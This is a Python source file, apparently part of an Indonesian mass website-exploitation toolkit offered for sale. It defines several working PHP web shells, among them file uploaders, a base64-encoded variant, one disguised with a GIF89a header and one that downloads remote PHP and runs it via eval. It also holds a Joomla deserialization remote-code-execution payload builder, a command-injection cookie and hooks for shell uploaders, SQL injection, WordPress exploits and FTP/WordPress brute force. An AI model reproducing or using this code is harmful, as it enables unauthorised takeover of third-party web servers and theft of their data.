import re
import os
import sys

try:
    from colorama import Fore, init
    import requests
    from pystyle import *
except:
    path = str(sys.argv[0]).split('/')
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"[!] Modul Belum Di Install !\nOtomatis Install Di Aktifkan...\n")
    os.system('pip install requests')
    os.system('pip install colorama')
    os.system('pip install pystyle')
    os.system(f'python3 {path}')

import os
import sys
import pytz
import time
import string
import base64
import subprocess
import random
from os import getcwd
from datetime import datetime
from urllib.parse import urlparse
from multiprocessing.dummy import Pool
from urllib3.exceptions import InsecureRequestWarning

# Add config directory to path for compatibility layers
config_path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'config')
if config_path not in sys.path:
    sys.path.insert(0, config_path)

from Tools import getSMTP, wsoShellUploaderModule, cms, Sqli
from Exploits import Wordpress, env
from BruteForce import FTPBruteForce

requests.urllib3.disable_warnings()
init(autoreset=True)


fr = Fore.RED
fg = Fore.GREEN
red = Fore.RED
green = Fore.GREEN
reset = Fore.RESET
yellow = Fore.YELLOW
blue = Fore.BLUE
mag = Fore.MAGENTA

wib = datetime.now(pytz.timezone('Asia/Jakarta')).strftime('[' + yellow + '%H:%M:%S' + reset + ']')

def failed(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<38} --> {}[{}FAIL !!{}]'.format(url, reset, fr, reset))

def bftimeout(url):
    return print('[' + yellow + 'BF' + reset + '][' + red + 'TIMEOUT' + reset + ']' + '-| {}'.format(url))

def succeswso(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}WSO{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesrandom(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}RANDOM{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesfuns(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}FILEFUNS{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesmar(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}MARIJUANA{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesx3x3(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}X3XE{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesbad(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}BAD{}]'.format(url, reset, fg, reset, fg, reset))

def succesindex(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}INDEX{}]'.format(url, reset, fg, reset, fg, reset))

def succescss(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}CSS{}]'.format(url, reset, fg, reset, fg, reset))

def succesalfa(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}ALFA{}]'.format(url, reset, fg, reset, fg, reset))

def succesxleet(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}XLEET{}]'.format(url, reset, fg, reset, fg, reset))

def succesthemes(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}THEMES{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesyanz(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}YANZ{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesclassapi(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}CLASS-API{}]'.format(url, reset, fg, reset, fg, reset))
    
def succestiny(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}TINY{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesusers(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}USERS{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesabout(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}ABOUT{}]'.format(url, reset, fg, reset, fg, reset))
    
def successimple(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}SIMPLE{}]'.format(url, reset, fg, reset, fg, reset))
    
def succesmini(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}MINI{}]'.format(url, reset, fg, reset, fg, reset))
 
def succesmailer(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}MAILER{}]'.format(url, reset, fg, reset, fg, reset))

def succesup(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}UP{}]'.format(url, reset, fg, reset, fg, reset))

def succeschosen(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}CHOSEN{}]'.format(url, reset, fg, reset, fg, reset))
 
def succesninja(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}[{}SUCCES{}] [{}NINJA{}]'.format(url, reset, fg, reset, fg, reset))
        
def notvuln(url):
    return print('[' + green + 'GET' + reset + ']' + wib + '-| {:<30} --> {}NOT VULN'.format(url, fr))
    
def vulnerable(url, vuln):
    return print('[' + green + 'VULN!' + reset + ']' + wib + '-| {:<30} --> {}It is vulnerable. {}'.format(url, fg, vuln))
    
def timeoutweb(url):
    return print('[' + fr + 'TIMEOUT' + reset + ']' + '-| {:<30}'.format(url))   
	
headers = {
   'Connection': 'keep-alive', 'Cache-Control': 'max-age=0', 
   'Upgrade-Insecure-Requests': '1', 
   'User-Agent': 'Mozlila/5.0 (Linux; Android 7.0; SM-G892A Bulid/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/60.0.3112.107 Moblie Safari/537.36', 
   'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8', 
   'Accept-Encoding': 'gzip, deflate', 
   'Accept-Language': 'en-US,en;q=0.9,fr;q=0.8', 
   'referer': 'www.google.com', 
   'Cookie': 'GC=; ON=exec; T=; g=echo Sp3ctra; j=system; xL='
    }

bannerbf = """  
  _                _        
 | |              | |       
 | |__  _ __ _   _| |_ ___  
 | '_ \| '__| | | | __/ _ \ 
 | |_) | |  | |_| | ||  __/ 
 |_.__/|_|   \__,_|\__\___| 
                            
XML-RPC | WP-LOGIN BRUTE FORCE                          
"""
bannerlogs = """
LOGS EXTRACTOR | with artificial intelligence logic

[!] This script can extract logs with very large sizes
which other scripts cannot load but this script can!
with complex logic
"""
Agent = {
	'User-Agent': 'Mozilla/5.0 (X11; Ubuntu; Linux i686; rv:28.0) Gecko/20100101 Firefox/28.0'
	}

shell = '''
<?php
echo "killz";
$files = @$_FILES["files"];
if ($files["name"] != '') {
    $fullpath = $_REQUEST["path"] . $files["name"];
    if (move_uploaded_file($files['tmp_name'], $fullpath)) {
        echo "<h1><a href='$fullpath'>OK-Click here!</a></h1>";
    }
}echo '<html><head><title>Upload files...</title></head><body><form method=POST enctype="multipart/form-data" action=""><input type=text name=path><input type="file" name="files"><input type=submit value="Up"></form></body></html>';
?>'''

shell_content = 'ICRzeXN0ZW0gPSAkX0dFVFsnYWRyaXYnXTsgaWYoJHN5c3RlbSA9PSAndnonKXskc2F3MSA9ICRfRklMRVNbJ2ZpbGUnXVsndG1wX25hbWUnXTskc2F3MiA9ICRfRklMRVNbJ2ZpbGUnXVsnbmFtZSddO2VjaG8gIjxmb3JtIG1ldGhvZD0nUE9TVCcgZW5jdHlwZT0nbXVsdGlwYXJ0L2Zvcm0tZGF0YSc+PGlucHV0IHR5cGU9J2ZpbGUnbmFtZT0nZmlsZScgLz48aW5wdXQgdHlwZT0nc3VibWl0JyB2YWx1ZT0nZmlsZScgLz48L2Zvcm0+IjsgbW92ZV91cGxvYWRlZF9maWxlKCRzYXcxLCRzYXcyKTt9ID8+YURyaXY0IFRPT0wgZnJlZQ=='
se = requests.session()
shell_2 = """GIF89a <?php echo 'Monster_V1'.'<br>'.'Uname:'.php_uname().'<br>'.$cwd = getcwd(); Echo '<center>  <form method="post" Joomla="_self" enctype="multipart/form-data">  <input type="file" size="20" name="uploads" /> <input type="submit" value="upload" />  </form>  </center></td></tr> </table><br>'; if (!empty ($_FILES['uploads'])) {     move_uploaded_file($_FILES['uploads']['tmp_name'],$_FILES['uploads']['name']);     Echo "<script>alert('upload Done'); 	 	 </script><b>Uploaded !!!</b><br>name : ".$_FILES['uploads']['name']."<br>size : ".$_FILES['uploads']['size']."<br>type : ".$_FILES['uploads']['type']; } ?>"""
shell = """ <?php echo 'Monster_V1'.'<br>'.'Uname:'.php_uname().'<br>'.$cwd = getcwd(); Echo '<center>  <form method="post" target="_self" enctype="multipart/form-data">  <input type="file" size="20" name="uploads" /> <input type="submit" value="upload" />  </form>  </center></td></tr> </table><br>'; if (!empty ($_FILES['uploads'])) {     move_uploaded_file($_FILES['uploads']['tmp_name'],$_FILES['uploads']['name']);     Echo "<script>alert('upload Done'); 	 	 </script><b>Uploaded !!!</b><br>name : ".$_FILES['uploads']['name']."<br>size : ".$_FILES['uploads']['size']."<br>type : ".$_FILES['uploads']['type']; } ?>"""
shell3 = """ <?php echo 'Monster_V1'.'<br>'.'Uname:'.php_uname().'<br>'.$cwd = getcwd(); Echo '<center>  <form method="post" target="_self" enctype="multipart/form-data">  <input type="file" size="20" name="uploads" /> <input type="submit" value="upload" />  </form>  </center></td></tr> </table><br>'; if (!empty ($_FILES['uploads'])) {     move_uploaded_file($_FILES['uploads']['tmp_name'],$_FILES['uploads']['name']);     Echo "<script>alert('upload Done'); 	 	 </script><b>Uploaded !!!</b><br>name : ".$_FILES['uploads']['name']."<br>size : ".$_FILES['uploads']['size']."<br>type : ".$_FILES['uploads']['type']; } ?>"""
shell_aDriv = """<aDriv4<?php echo '<pre>'.php_uname()."\n".'<br/><form method="post" enctype="multipart/form-data"><input type="file" name="__"><input name="_" type="submit" value="Upload"></form>';if($_POST){if(@copy($_FILES['__']['tmp_name'], $_FILES['__']['name'])){echo 'OK';}else{echo 'ER';}}?>"""
up = 'files/raiz0.php'
JCEUpload = 'files/XxX.php'
ok = 'files/u3p.php'
shell_name = str(time.time())[:-3]
filenamex = "Monster_" + str(shell_name) + ".php.php"
filename = "Monster_" + shell_name + ".php"
JCE = 'files/vuln.php'
jceupshell = 'files/098.php'
index = 'files/Monster.txt'
shell_mkfile = """<?php $system = $_GET['f']; if($system == 'f'){$saw1 = $_FILES['file']['tmp_name'];$saw2 = $_FILES['file']['name'];echo "<form method='POST' enctype='multipart/form-data'><input type='file'name='file' /><input type='submit' value='file' /></form>"; move_uploaded_file($saw1,$saw2);} ?><?php error_reporting(0); echo "AnonymousFox "; $code = $_GET["php"]; if (empty($code) or !stristr($code, "http")){ exit; } else { $php=file_get_contents($code); if (empty($php)){ $php = curl($code); } $php=str_replace("<?php", "", $php); $php=str_replace("<?php", "", $php); $php=str_replace("?>", "", $php); eval($php); } function curl($url) { $curl = curl_init(); curl_setopt($curl, CURLOPT_TIMEOUT, 40); curl_setopt($curl, CURLOPT_RETURNTRANSFER, TRUE); curl_setopt($curl, CURLOPT_URL, $url); curl_setopt($curl, CURLOPT_USERAGENT, "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:43.0) Gecko/20100101 Firefox/43.0"); curl_setopt($curl, CURLOPT_FOLLOWLOCATION, TRUE); if (stristr($url,"https://")) { curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0); curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0); } curl_setopt($curl, CURLOPT_HEADER, false); return curl_exec ($curl); } ?>"""
shell_upload = """<?php $system = $_GET['f']; if($system == 'f'){$saw1 = $_FILES['file']['tmp_name'];$saw2 = $_FILES['file']['name'];echo "<form method='POST' enctype='multipart/form-data'><input type='file'name='file' /><input type='submit' value='file' /></form>"; move_uploaded_file($saw1,$saw2);} ?><?php error_reporting(0); echo "AnonymousFox "; $code = $_GET["php"]; if (empty($code) or !stristr($code, "http")){ exit; } else { $php=file_get_contents($code); if (empty($php)){ $php = curl($code); } $php=str_replace("<?php", "", $php); $php=str_replace("<?php", "", $php); $php=str_replace("?>", "", $php); eval($php); } function curl($url) { $curl = curl_init(); curl_setopt($curl, CURLOPT_TIMEOUT, 40); curl_setopt($curl, CURLOPT_RETURNTRANSFER, TRUE); curl_setopt($curl, CURLOPT_URL, $url); curl_setopt($curl, CURLOPT_USERAGENT, "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:43.0) Gecko/20100101 Firefox/43.0"); curl_setopt($curl, CURLOPT_FOLLOWLOCATION, TRUE); if (stristr($url,"https://")) { curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0); curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0); } curl_setopt($curl, CURLOPT_HEADER, false); return curl_exec ($curl); } ?>"""
shell_language = '''<?php error_reporting(0);echo("kill_the_net<form method='POST' enctype='multipart/form-data'><input type='file'name='f' /><input type='submit' value='up' /></form>");@copy($_FILES['f']['tmp_name'],$_FILES['f']['name']);echo("<a href=".$_FILES['f']['name'].">".$_FILES['f']['name']."</a>");?>'''
rz = shell_upload
login = rz

def clear():
    os.system("cls") if os.name == "nt" else os.system("clear")

def createDirectory():
    if not os.path.exists("results"):
        os.makedirs("results")

def createDirectorys():
    if not os.path.exists("cms"):
        os.makedirs("cms")
        
def createDirectoryd():
    if not os.path.exists("results_logs"):
        os.makedirs("results_logs")
        
class Eval:
    def __init__(self):
        self.headers = {
                        'Connection': 'keep-alive',
                        'Cache-Control': 'max-age=0',
                        'Upgrade-Insecure-Requests': '1',
                        'User-Agent': 'Mozlila/5.0 (Linux; Android 7.0; SM-G892A Build/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/60.0.3112.107 Mobile Safari/537.36',
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
                        'Accept-Encoding': 'gzip, deflate',
                        'Accept-Language': 'en-US,en;q=0.9,fr;q=0.8',
                        'referer': 'www.google.com'
        }
        self.shell_content = """<?php echo "Black Bot" ?>"""

    def url_domain(self, site):
        site = re.sub(r'^https?://', '', site)
        site = re.sub(r'/.*', '', site)
        return site

def domain(site):
    if site.startswith("http://"):
        site = site.replace("http://", "")
    elif site.startswith("https://"):
        site = site.replace("https://", "")
    if 'www.' in site:
        site = site.replace("www.", "")
    site = site.rstrip()
    if site.split('/'):
        site = site.split('/')[0]
    while site[-1] == "/":
        pattern = re.compile('(.*)/')
        sitez = re.findall(pattern, site)
        site = sitez[0]
    return site

def addWWW(site):
    if site.startswith("http://"):
        site = site.replace("http://", "http://www.")
    elif site.startswith("https://"):
        site = site.replace("https://", "https://www.")
    else:
        site = 'http://www.' + site
    return site
    
def id_generator(size=5, chars=string.ascii_uppercase + string.digits):
    return ('').join(random.choice(chars) for _ in range(size))
    
def ran(length):
    letters = string.hexdigits
    return ('').join(random.choice(letters) for i in range(length))
    
def rce_url(url, user_agent):
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 5_0 like Mac OS X) AppleWebKit/534.46 (KHTML, like Gecko) Version/5.1 Mobile/9A334 Safari/7534.48.3',
            'x-forwarded-for': user_agent
        }
        cookies = requests.get(url, headers=headers).cookies
        for _ in range(3):
            response = requests.get(url, headers=headers, cookies=cookies)
        return response
    except:
        pass

def generate_payload(php_payload):
    try:
        php_payload = "eval({0})".format(php_str_noquotes(php_payload))
        terminate = '\xf0\xfd\xfd\xfd';
        exploit_template = r'''}__test|O:21:"JDatabaseDriverMysqli":3:{s:2:"fc";O:17:"JSimplepieFactory":0:{}s:21:"\0\0\0disconnectHandlers";a:1:{i:0;a:2:{i:0;O:9:"SimplePie":5:{s:8:"sanitize";O:20:"JDatabaseDriverMysql":0:{}s:8:"feed_url";'''
        injected_payload = "{};JFactory::getConfig();exit".format(php_payload)
        exploit_template += r'''s:{0}:"{1}"'''.format(str(len(injected_payload)), injected_payload)
        exploit_template += r''';s:19:"cache_name_function";s:6:"assert";s:5:"cache";b:1;s:11:"cache_class";O:20:"JDatabaseDriverMysql":0:{}}i:1;s:4:"init";}}s:13:"\0\0\0connection";b:1;}''' + terminate
        return exploit_template
    except:
        pass
        
code_shell = Eval()
banners = '''\n⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⡴⠶⢤⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠀⣠⡴⠞⠳⠶⠦⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠾⠋⠀⠀⠀⠀⠹⣧⠀⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⣰⠏⠀⠀⠀⠀⠀⠀⠉⠳⣦⡀⠀⠀⠀⠀⠀⠀⣤⡾⠿⣷⠀⠀⠀⢠⡞⠁⠀⠀⠀⠀⠀⠀⠀⢹⡆⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⠀⣤⠤⠼⢤⡿⠃⠀⠼⠟⠻⠿⡤⠛⠀⠀⠀⠀⣠⣼⣤⣀⠀⠀⣿⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⢸⡇⠀⠀⣴⠖⠒⢶⡦⠀⠀⠀⠁⠀⠀⠀⠀⠀⠁⠀⠀⠀⠀⠀⠀⠀⠁⠀⠠⠀⠀⠻⣦⣄⣹⡄⠀⢹⡄⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⢸⡄⠀⠀⡏⣠⡾⢻⠇⠠⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⠀⠙⢿⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⢸⡄⠀⠘⢷⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⣾⠄⣀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠁⠠⠜⢧⡀⠀⠀⠀⠀⠀\n⠀⠀⣴⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣤⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠳⣄⠀⠀⠀\n⢀⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⡆⠀⠀⠀⢀⣀⠀⠀⠀⠀⣿⣿⣿⡆⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⢀⠙⣧⠀⠀\n⣼⡍⠀⣀⡀⠀⠀⠀⠀⠀⠐⠀⠀⠀⠐⠄⠛⠿⠛⠁⠀⠀⠰⠏⠙⠷⠀⠀⠀⠈⠉⠉⠀⢠⠀⠀⠀⠀⠀⠀⠀⠀⠀⡟⠶⣼⡇⠀\n⣿⣷⠞⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⠀⠁⠀⠀⠀⢰⣀⠘⣇⠀\n⣿⠀⢀⡴⠲⠀⠀⠀⠀⠀⠒⠀⠐⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣷⡟⠀\n⠹⣞⠋⢀⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠇⣰⠇⠀⠀\n⠀⠻⣄⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡼⠋⠀⠀⠀\n⠀⠀⠙⠷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⡴⠋⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠈⠙⣷⠶⡤⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠋⢹⡆⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠀⢀⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣇⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠀⢸⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢿⣤⡴⠖⠶⣄⠀\n⠀⠀⠀⠀⠀⣿⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠀⠀⠀⢸⡆\n⠀⠀⠀⣴⠞⢻⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⠇⠀⠀⣠⡿⠀\n⠀⠀⠀⢿⡀⠀⢿⡀⠀⠀⠀⠀⠀⢸⡆⠀⠀⠀⠀⠀⣄⠀⠀⠀⠀⠀⢠⠀⠀⠀⠀⠀⢸⠀⠀⠀⠀⠀⠀⠀⣠⡟⣀⣴⡾⠛⢈⠀\n⠀⠀⠀⠐⠛⠶⣤⣽⣶⣄⠀⠀⠀⠸⣇⡀⠀⠀⠤⠴⣿⠀⠀⠀⠀⠀⢸⡶⠶⠀⠀⢀⣿⠐⠀⣀⣀⣠⣤⠾⠛⠛⠋⡁⠀⠀⠀⠀\n⠀⠀⠀⠐⠀⠀⠤⠄⠈⠉⠛⠛⠶⠶⢿⣄⠀⠄⠀⣠⣧⣤⣤⣤⡤⠶⠾⣇⠀⠀⢐⣽⠟⠛⢛⠉⠍⠁⠀⠐⠀⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⠙⡷⠖⣟⣋⣀⣀⣀⣀⠀⠀⠀⠈⠛⠛⠋⠥⠀⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀\n⠀⠀⠀⠀⠀\n8888b.     db    88b 88 8888b.  88 888888 88""Yb \n 8I  Yb   dPYb   88Yb88  8I  Yb 88 88__   88__dP \n 8I  dY  dP__Yb  88 Y88  8I  dY 88 88""   88"Yb  \n8888Y"  dP""""Yb 88  Y8 8888Y"  88 888888 88  Yb \n\n[!] jika kamu membeli tools ini tidak di @mrd4nd2\nberarti resseler.\n\n\n'''
banner = f"""
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣀⣀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⡿⠿⢿⣿⣷⣠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆⣷⣠⣴⣶⣶⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠻⢿⡄⠀⠀⠹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⣿⣿⣟⠉⢹⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠛⠿⠿⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⢀⣀⣀⠀⠀⠀⠀⠀⣰⣿⣿⡟⠁⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠈⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⣴⣾⣿⣿⣿⣿⣶⡀⢀⣾⣿⣿⠋⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⠀⠹⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⢸⣿⡁⠀⠀⢀⣿⣿⢇⣾⣿⣿⠃⠀⠀⠀⠀⠀⠀⣿⡈⠙⢿⣿⣿⣿⠿⠋⢩⡇⠀⠀⠀⠀⠀⠀⠙⣿⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀
										⠈⠛⠛⣠⣴⣿⡿⠋⢸⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⣿⣿⣶⣾⣿⣿⣿⣷⣶⣿⡇⠀⠀⠀⠀⠀⠀⠀⣻⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⣠⣾⣿⡿⠋⠀⠀⢻⣿⣿⣷⡀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⢠⣿⣿⣏⣠⣤⣶⣤⠀⠀⠀⠀
										⢰⣿⣿⣟⠀⠀⠀⠀⠘⢿⣿⣿⣿⣷⣶⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣤⣤⣴⣿⣿⣿⣿⠋⠀⠀⠀⠀⠀⠀⠀
										⢸⣿⣿⣿⣦⣄⣀⠀⠀⠀⠉⠙⠛⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠛⠉⢻⣿⣄⠀⠀⠀⠀⠀⠀⠀
										⠀⠙⠿⣿⣿⣿⣿⣿⣿⣿⣶⣶⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠈⢿⣿⣶⣄⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠈⠉⠉⠙⠛⠛⠛⠛⠛⣿⣿⣿⣿⠟⢋⣿⣿⣿⡿⠋⠙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣆⠀⠀⠀⠀⠙⢿⣿⣧⡀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⠟⠁⠀⣿⣿⣿⠟⠀⠀⢀⣿⣿⣿⡿⢿⣿⣿⣿⣿⣿⣿⣆⠀⠀⠀⠀⠈⢿⣿⣷⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⠏⠀⠀⢸⣿⣿⣿⠀⠀⠀⢸⣿⣿⣿⠀⠈⢻⣿⣿⣿⢿⣿⣿⣦⡀⠀⠀⠀⣸⣿⣿⠀⣀⡄
